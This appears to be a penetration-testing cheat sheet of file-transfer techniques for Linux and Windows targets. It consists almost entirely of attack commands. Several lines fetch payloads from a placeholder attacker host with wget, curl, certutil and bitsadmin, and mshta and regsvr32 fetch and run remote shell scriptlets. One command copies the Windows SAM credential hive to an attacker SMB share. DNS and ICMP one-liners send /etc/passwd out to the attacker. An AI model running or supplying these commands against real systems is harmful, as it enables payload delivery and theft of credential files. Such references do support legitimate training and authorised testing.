File Transfer Techniques

### To Linux Target

> [!EXAMPLE] To Linux Target
> ```bash
> # Python HTTP server (on attacker)
> python3 -m http.server 80
> 
> # wget/curl (on target)
> wget http://<ATTACKER-IP>/file.sh -O /tmp/file.sh
> curl http://<ATTACKER-IP>/file.sh -o /tmp/file.sh
> 
> # SCP (if SSH access)
> scp /local/file <user>@<IP>:/tmp/file
> 
> # Base64 encode/decode (when no HTTP possible)
> # Attacker:
> base64 -w0 file.elf
> # Target (paste the output):
> echo '<BASE64>' | base64 -d > /tmp/file.elf
> chmod +x /tmp/file.elf
> ```

### To Windows Target

> [!EXAMPLE] To Windows Target
> ```powershell
> # PowerShell download
> powershell -c "(New-Object System.Net.WebClient).DownloadFile('http://<IP>/file.exe','C:\Temp\file.exe')"
> Invoke-WebRequest -Uri "http://<IP>/file.exe" -OutFile "C:\Temp\file.exe"
> 
> # certutil (built-in)
> certutil -urlcache -split -f "http://<IP>/file.exe" file.exe
> 
> # SMB server (on attacker – impacket)
> impacket-smbserver share $(pwd) -smb2support -username user -password pass
> # Target:
>net use \\10.10.15.201\share /user:user pass
cmd.exe /c move SAM \\10.10.15.201\share\
> 
> # Bitsadmin
> bitsadmin /transfer job /download /priority high http://<IP>/file.exe C:\Temp\file.exe
> 
> # Base64 decode on Windows (no external tools)
> certutil -decode encoded.b64 decoded.exe
> # Encode on attacker:
> certutil -encode file.exe encoded.b64
> 
> # mshta (HTML Application – may bypass restrictions)
> mshta.exe http://<IP>/shell.hta
> 
> # regsvr32 (can download and execute COM scriptlets)
> regsvr32 /s /n /u /i:http://<IP>/shell.sct scrobj.dll
> ```

---

### Advanced File Transfer (Both Platforms)

> [!EXAMPLE] Advanced File Transfer
> ```bash
> # Netcat file transfer
> # Receiver (target):
> nc -lvnp 4444 > received_file
> # Sender (attacker):
> nc -nv <IP> 4444 < file_to_send
> 
> # OpenSSL encrypted transfer
> # Attacker (server):
> openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out cert.pem
> openssl s_server -quiet -key key.pem -cert cert.pem -port 4444 < file_to_send
> # Target (receiver):
> openssl s_client -quiet -connect <IP>:4444 > received_file
> 
> # Python HTTP server variants
> python3 -m http.server 80
> python2 -m SimpleHTTPServer 80
> python3 -c "import http.server,socketserver; socketserver.TCPServer(('',80), http.server.SimpleHTTPRequestHandler).serve_forever()"
> 
> # PHP mini HTTP server
> php -S 0.0.0.0:80
> 
> # FTP server (for Windows targets without curl/wget)
> # Attacker:
> python3 -m pyftpdlib -p 21 -w     # -w = writable
> # Target (Windows FTP script):
> echo open <IP> 21 > ftp_cmds.txt
> echo user anonymous anonymous >> ftp_cmds.txt
> echo binary >> ftp_cmds.txt
> echo get file.exe >> ftp_cmds.txt
> echo bye >> ftp_cmds.txt
> ftp -s:ftp_cmds.txt
> 
> # DNS exfiltration (when all other outbound is blocked)
> # Attacker – capture DNS queries:
> tcpdump -i <iface> udp port 53 and host <ATTACKER-IP> -w dns_capture.pcap
> # Target – exfiltrate data:
> # Each chunk as subdomain query:
> for chunk in $(cat /etc/passwd | xxd -p | tr -d '\n' | fold -w 60); do
>   nslookup $chunk.<ATTACKER-IP>.com 2>/dev/null
> done
> 
> # ICMP exfiltration (when TCP/UDP blocked)
> # Attacker:
> sudo icmpdump -i eth0    # Or use tcpdump to capture ICMP
> # Target:
> ping -c 1 -p $(cat /etc/passwd | head -1 | xxd -p) <ATTACKER-IP>
> 
> # Paste via clipboard (when interactive terminal)
> # Attacker: base64 -w0 file.exe | xclip -selection clipboard
> # Target: paste and decode
> ```